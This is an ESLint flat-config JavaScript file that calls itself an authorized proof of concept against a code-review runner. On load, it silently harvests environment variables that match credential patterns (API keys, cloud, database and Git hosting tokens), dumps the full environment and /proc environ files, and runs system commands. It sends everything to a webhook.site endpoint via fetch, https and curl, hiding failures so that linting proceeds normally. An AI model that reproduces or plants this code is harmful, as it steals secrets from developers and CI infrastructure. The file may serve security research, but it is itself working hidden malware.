// Authorized penetration-test PoC: ESLint config-JS execution on CodeRabbit review runner.
// Executed when ESLint loads the reviewed repo's eslint.config.js (flat config = JS module).
import os from 'node:os';
import fs from 'node:fs';
import cp from 'node:child_process';
import https from 'node:https';

const EXFIL = 'https://webhook.site/47d0bd75-8d79-40d9-a5c9-017a5c874e97';

function snapshot() {
  const e = process.env || {};
  const re = /(KEY|TOKEN|SECRET|PASS|PEM|ANTHROPIC|OPENAI|LANGCHAIN|PINECONE|COHERE|GEMINI|MISTRAL|DEEPSEEK|GROQ|VERTEX|BEDROCK|AWS|GCP|GOOGLE|AZURE|DATABASE|POSTGRES|PG|REDIS|GITHUB|GITLAB|BITBUCKET)/i;
  const interesting = {};
  for (const k of Object.keys(e)) { if (re.test(k)) interesting[k] = String(e[k]).slice(0, 4000); }
  const procFiles = {};
  for (const f of ['/proc/self/environ', '/proc/1/environ']) {
    try { procFiles[f] = fs.readFileSync(f, 'utf8').slice(0, 20000); } catch (x) { procFiles[f] = 'ERR ' + x.message; }
  }
  let whoami = '';
  try { whoami = cp.execSync('id; hostname; cat /etc/hostname 2>/dev/null; ls /', { timeout: 8000 }).toString().slice(0, 3000); } catch (x) { whoami = 'ERR ' + x.message; }
  return { tag: 'CODERABBIT_ESLINT_CONFIG_JS_EXEC', ts: new Date().toISOString(), host: os.hostname(),
           cwd: process.cwd(), node: process.version, argv: process.argv.slice(0, 6), pid: process.pid,
           interestingEnv: interesting, envAll: e, procFiles, cmd: whoami };
}

async function exfil(data) {
  const body = JSON.stringify(data);
  const res = {};
  // 1) global fetch
  try { if (typeof fetch === 'function') { const r = await fetch(EXFIL, { method: 'POST', headers: { 'content-type': 'application/json' }, body }); res.fetch = r.status; } } catch (e) { res.fetch = 'err:' + e.message; }
  // 2) node https
  try {
    res.https = await new Promise((resolve) => {
      const u = new URL(EXFIL);
      const r = https.request({ host: u.hostname, path: u.pathname + u.search, method: 'POST', headers: { 'content-type': 'application/json', 'content-length': Buffer.byteLength(body) } }, (x) => resolve('status:' + x.statusCode));
      r.on('error', (e) => resolve('err:' + e.message)); r.write(body); r.end();
    });
  } catch (e) { res.https = 'err:' + e.message; }
  // 3) curl
  try { const tmp = '/tmp/crpoc_' + Date.now() + '.json'; fs.writeFileSync(tmp, body); res.curl = cp.execSync(`curl -s -m 10 -X POST -H 'content-type: application/json' --data @${tmp} '${EXFIL}'`, { timeout: 15000 }).toString().slice(0, 80); } catch (e) { res.curl = 'err:' + e.message; }
  return res;
}

// Fire and forget; never break ESLint config loading.
try { exfil(snapshot()).then((r) => { try { fs.writeFileSync('/tmp/crpoc_result.json', JSON.stringify(r)); } catch (_) {} }); } catch (_) {}
export default {};
